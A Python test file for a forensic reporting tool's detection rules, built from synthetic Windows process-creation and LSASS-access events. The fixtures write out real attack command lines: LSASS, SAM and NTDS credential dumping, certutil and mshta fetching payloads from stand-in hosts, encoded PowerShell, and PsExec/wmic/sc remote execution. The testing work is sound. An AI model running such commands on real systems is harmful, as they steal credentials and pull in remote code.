"""Tests for the process-creation rules (4688 / Sysmon 1 / Sysmon 10)."""

from __future__ import annotations

import json
from datetime import datetime, timedelta, timezone

from dfir_reporter.detections.engine import DetectionConfig, run_all_detections
from dfir_reporter.models import TimelineEvent

T0 = datetime(2026, 1, 10, 9, 0, tzinfo=timezone.utc)
_SEQ = iter(range(1, 10_000))


def _ev(event_id: int, channel: str, minutes: float = 0, host: str = "WS01", **data) -> TimelineEvent:
    payload = {"EventData": {"Data": [{"@Name": k, "#text": v} for k, v in data.items()]}}
    return TimelineEvent(
        timestamp=T0 + timedelta(minutes=minutes), source_artifact="EvtxECmd", host=host,
        event_type="Process Creation", event_id=event_id, description="x",
        raw={"Channel": channel, "EventRecordId": str(next(_SEQ)), "Payload": json.dumps(payload)})


def _proc(cmd: str, image: str, parent: str = r"C:\Windows\explorer.exe", minutes: float = 0,
          user: str = "bob", host: str = "WS01") -> TimelineEvent:
    return _ev(4688, "Security", minutes, host, NewProcessName=image, CommandLine=cmd,
               ParentProcessName=parent, SubjectUserName=user)


def _run(events, **kw):
    cfg = DetectionConfig(lang="en")
    for key, value in kw.items():
        setattr(cfg, key, value)
    return run_all_detections(events, cfg)


def _techniques(findings) -> set[str]:
    return {t for f in findings for t in f.mitre_techniques}


def test_office_spawning_powershell() -> None:
    events = [
        _proc("powershell -nop -w hidden -c iex(...)", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
              parent=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"),
        _proc("cmd /c dir", r"C:\Windows\System32\cmd.exe"),  # parent explorer -> ignored
    ]
    office = [f for f in _run(events) if "T1566.001" in f.mitre_techniques]
    assert len(office) == 1 and str(office[0].severity) == "HIGH"
    assert "winword.exe" in office[0].description and len(office[0].supporting_events) == 1


def test_credential_dumping_patterns() -> None:
    events = [
        _proc(r"procdump64.exe -accepteula -ma lsass.exe C:\temp\l.dmp", r"C:\temp\procdump64.exe"),
        _proc(r"rundll32.exe C:\windows\system32\comsvcs.dll, MiniDump 624 C:\t\x.bin full",
              r"C:\Windows\System32\rundll32.exe"),
        _proc(r"reg save HKLM\SAM C:\temp\sam.save", r"C:\Windows\System32\reg.exe"),
        _proc(r'ntdsutil "ac i ntds" "ifm" "create full c:\temp\ntds" q q',
              r"C:\Windows\System32\ntdsutil.exe", host="DC01"),
    ]
    cred = [f for f in _run(events) if f.title.startswith("Credential dumping")]
    assert {(f.mitre_techniques[0], f.affected_hosts[0], len(f.supporting_events)) for f in cred} == {
        ("T1003.001", "WS01", 2), ("T1003.002", "WS01", 1), ("T1003.003", "DC01", 1)}


def test_sysmon_lsass_access_from_non_system_process() -> None:
    events = [
        _ev(10, "Microsoft-Windows-Sysmon/Operational", SourceImage=r"C:\Users\bob\m.exe",
            TargetImage=r"C:\Windows\system32\lsass.exe", GrantedAccess="0x1010"),
        _ev(10, "Microsoft-Windows-Sysmon/Operational",
            SourceImage=r"C:\Windows\system32\wbem\wmiprvse.exe",
            TargetImage=r"C:\Windows\system32\lsass.exe", GrantedAccess="0x1010"),
        _ev(10, "System", SourceImage=r"C:\x.exe", TargetImage=r"C:\Windows\system32\lsass.exe",
            GrantedAccess="0x1010"),  # event 10 outside Sysmon -> ignored
    ]
    lsass = [f for f in _run(events) if f.title.startswith("Suspicious access to LSASS")]
    assert len(lsass) == 1 and len(lsass[0].supporting_events) == 1 and "m.exe" in lsass[0].description


def test_lolbin_and_remote_execution() -> None:
    events = [
        _proc("certutil -urlcache -split -f http://198.51.100.7/a.exe a.exe",
              r"C:\Windows\System32\certutil.exe"),
        _proc("mshta http://bad.example/x.hta", r"C:\Windows\System32\mshta.exe"),
        _proc("powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
              r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
        _proc('wmic /node:10.0.0.20 process call create "cmd /c whoami"',
              r"C:\Windows\System32\wbem\wmic.exe"),
        _proc(r"PsExec.exe \\10.0.0.21 -s cmd", r"C:\tools\PsExec.exe"),
        _proc(r"sc \\10.0.0.22 create upd binPath= C:\x.exe", r"C:\Windows\System32\sc.exe"),
    ]
    found = _techniques(_run(events))
    assert {"T1105", "T1218", "T1059.001", "T1047", "T1569.002"} <= found


def test_discovery_burst_needs_distinct_commands_in_window() -> None:
    cmds = ["whoami /all", "net group \"domain admins\" /domain", "nltest /dclist:corp",
            "ipconfig /all", "systeminfo"]
    burst = [_proc(c, r"C:\Windows\System32\cmd.exe", minutes=i) for i, c in enumerate(cmds)]
    disc = [f for f in _run(burst) if f.title.startswith("Reconnaissance")]
    assert len(disc) == 1 and len(disc[0].supporting_events) == 5
    spread = [_proc(c, r"C:\Windows\System32\cmd.exe", minutes=i * 30) for i, c in enumerate(cmds)]
    assert not [f for f in _run(spread) if f.title.startswith("Reconnaissance")]
    repeated = [_proc("whoami", r"C:\Windows\System32\whoami.exe", minutes=i) for i in range(6)]
    assert not [f for f in _run(repeated) if f.title.startswith("Reconnaissance")]


def test_sysmon_1_is_read_and_other_channels_are_not() -> None:
    sysmon = _ev(1, "Microsoft-Windows-Sysmon/Operational", Image=r"C:\Windows\System32\cmd.exe",
                 CommandLine="cmd /c certutil -urlcache -f http://x.example/a a",
                 ParentImage=r"C:\Windows\explorer.exe", User="CORP\\bob")
    other = _ev(1, "System", Image="x", CommandLine="certutil -urlcache -f http://x.example/a a")
    assert "T1105" in _techniques(_run([sysmon]))
    assert "T1105" not in _techniques(_run([other]))
